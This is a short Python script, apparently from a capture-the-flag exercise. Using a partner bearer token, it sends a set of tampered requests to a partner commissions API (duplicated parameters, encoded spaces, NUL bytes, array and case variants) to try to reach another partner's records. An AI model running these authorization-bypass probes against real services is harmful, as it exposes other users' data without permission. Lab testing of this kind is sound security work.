import json, urllib.request, urllib.error, time
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
ptok=open("/tmp/argus_ctf_ferrymoor/partner_token_fresh.txt").read().strip()
def req(path,token=ptok):
    h={"Accept":"application/json","User-Agent":"argus/1.0"}
    if token: h["Authorization"]="Bearer "+token
    r=urllib.request.Request(BASE+path,headers=h,method="GET")
    try:
        with urllib.request.urlopen(r,timeout=30) as resp: return resp.status,resp.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return -1,str(e)

V="PA-3RYPFXUC"; M="PA-COCHVMFM"
variants=[
 ("dup_M_then_V", f"/api/partner/v1/commissions?partner={M}&partner={V}"),
 ("dup_V_then_M", f"/api/partner/v1/commissions?partner={V}&partner={M}"),
 ("V_plus_empty", f"/api/partner/v1/commissions?partner={V}&partner="),
 ("V_trailing_pct20", f"/api/partner/v1/commissions?partner={V}%20"),
 ("V_leading_pct20", f"/api/partner/v1/commissions?partner=%20{V}"),
 ("lowercase", f"/api/partner/v1/commissions?partner=pa-3rypfxuc"),
 ("partner_id_param", f"/api/partner/v1/commissions?partner_id={V}"),
 ("Partner_caps", f"/api/partner/v1/commissions?Partner={V}"),
 ("semicolon", f"/api/partner/v1/commissions?partner={M};partner={V}"),
 ("nul", f"/api/partner/v1/commissions?partner={M}%00{V}"),
 ("array", f"/api/partner/v1/commissions?partner[]={V}"),
 ("V_only", f"/api/partner/v1/commissions?partner={V}"),
 ("no_param", "/api/partner/v1/commissions"),
]
for name,p in variants:
    s,b=req(p)
    print(name, s, b[:180])
    time.sleep(0.8)
